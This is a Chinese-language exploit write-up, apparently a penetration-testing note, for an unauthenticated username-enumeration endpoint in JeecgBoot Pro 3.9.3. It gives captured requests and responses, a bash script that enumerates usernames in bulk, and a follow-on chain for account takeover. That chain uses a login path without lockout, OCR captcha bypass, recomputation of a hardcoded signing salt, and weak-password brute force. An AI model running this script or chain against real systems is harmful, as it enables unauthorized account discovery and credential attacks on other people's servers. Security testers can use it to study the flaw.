# JeecgBoot Pro 3.9.3 /sys/user/checkOnlyUser 未授权用户名枚举

## 一句话
`GET /jeecgboot/sys/user/checkOnlyUser?username=<name>` 零鉴权 → 「用户账号已存在」=存在，`success:true` + 空 message =不存在。

## 0. 指纹确认（可选，建议做）
```bash
curl -sS -k --noproxy '*' "https://$HOST/jeecgboot/v3/api-docs" -o api-docs.json -w '%{http_code} %{size_download}\n'
grep -o 'checkOnlyUser' api-docs.json | head
```
JeecgBoot Pro 的 springdoc 默认匿名可读；能读到 `sys/user/checkOnlyUser` 即确认版本面。

## 1. 原始请求/响应（实测）

存在账号：
```
GET /jeecgboot/sys/user/checkOnlyUser?username=admin HTTP/1.1
Host: <HOST>
User-Agent: Mozilla/5.0
```
```
HTTP/1.1 200
Content-Type: application/json

{"code":0,"message":"用户账号已存在","result":true,"success":false,"timestamp":1794524828257}
```

不存在账号（负控）：
```
GET /jeecgboot/sys/user/checkOnlyUser?username=zzprobe_38827_nouser HTTP/1.1
Host: <HOST>
```
```
HTTP/1.1 200

{"code":0,"message":"","result":true,"success":true}
```

缺参数（SQL 异常文案外泄）：
```
GET /jeecgboot/sys/user/checkOnlyUser
```
```
{"code":0,"message":"Expected one result (or null) to be returned by selectOne(), but found: 5"}
```

## 2. 同族登录辅助端点（同批匿名可用）
```
GET /jeecgboot/sys/getEncryptedString
→ {"code":0,"result":{"iv":"1234567890hjlkew","key":"1234567890adbcde"},"success":true}
```
前端登录报文用的 AES key/iv 为硬编码常量且对匿名公开 → 口令加密形同虚设。
另有 `/jeecgboot/sys/smsCheckCaptcha`（短信码 + 图形码校验）同样匿名可达，可用于手机号侧探测。

## 3. 批量枚举脚本
```bash
#!/usr/bin/env bash
# usage: ./jeecg_checkuser.sh https://host users.txt
HOST="$1"; LIST="$2"
while read -r u; do
  [ -z "$u" ] && continue
  r=$(curl -sS -k --noproxy '*' --get --data-urlencode "username=$u" \
        -w '\n%{http_code}' "$HOST/jeecgboot/sys/user/checkOnlyUser")
  code="${r##*$'\n'}"
  body="${r%$'\n'*}"
  if printf '%s' "$body" | grep -q '用户账号已存在'; then
    echo "[EXISTS] $u"
  elif printf '%s' "$body" | grep -q '"success":true'; then
    echo "[absent] $u"
  else
    echo "[?] $u http=$code $body"
  fi
  sleep 1
done < "$LIST"
```

## 4. 后续利用链
1. 用枚举到的真实账号名喂给登录入口：
   - `/jeecgboot/sys/login`（默认入口，失败 5 次/10 分钟锁定，但锁定按「原始用户名串」大小写分别计数）
   - `/jeecgboot/advert/custom/login`（advert 模块白名单入口，不套用失败锁定）
2. 验证码：`GET /jeecgboot/sys/randomImage/{checkKey}` 取图，tesseract/OCR 通过。
3. 签名：前端 `/js/signMd5Utils-<hash>.js` 内含 X-Sign 硬编码盐，可离线复算 X-Sign 绕过验签。
4. 口令字典：结合已确认存在的 admin 类账号 + 常见弱口令。

## 5. 判据速查
| 现象 | 结论 |
|---|---|
| `message":"用户账号已存在"` + `success:false` | 账号存在 |
| `success:true` + `message":""` | 账号不存在 |
| `Expected one result ... found: N` | 缺参数；同时泄露底层 MyBatis 异常 |
| 返回 HTML / 200 但非 JSON | 代理页或 SPA 回落 → 加 `--noproxy '*'` 复核 |
| 全部 success=true | 路径错（缺 `/jeecgboot`）或非 Pro 版 |

## 6. 风险与注意
- 只读接口，不写库，可安全重复调用。
- 属低危信息泄露；但它是「口令爆破前的账号确认步骤」，配合无锁定登录入口后整体风险上升。
- 请勿把真实口令/凭据写入本条目。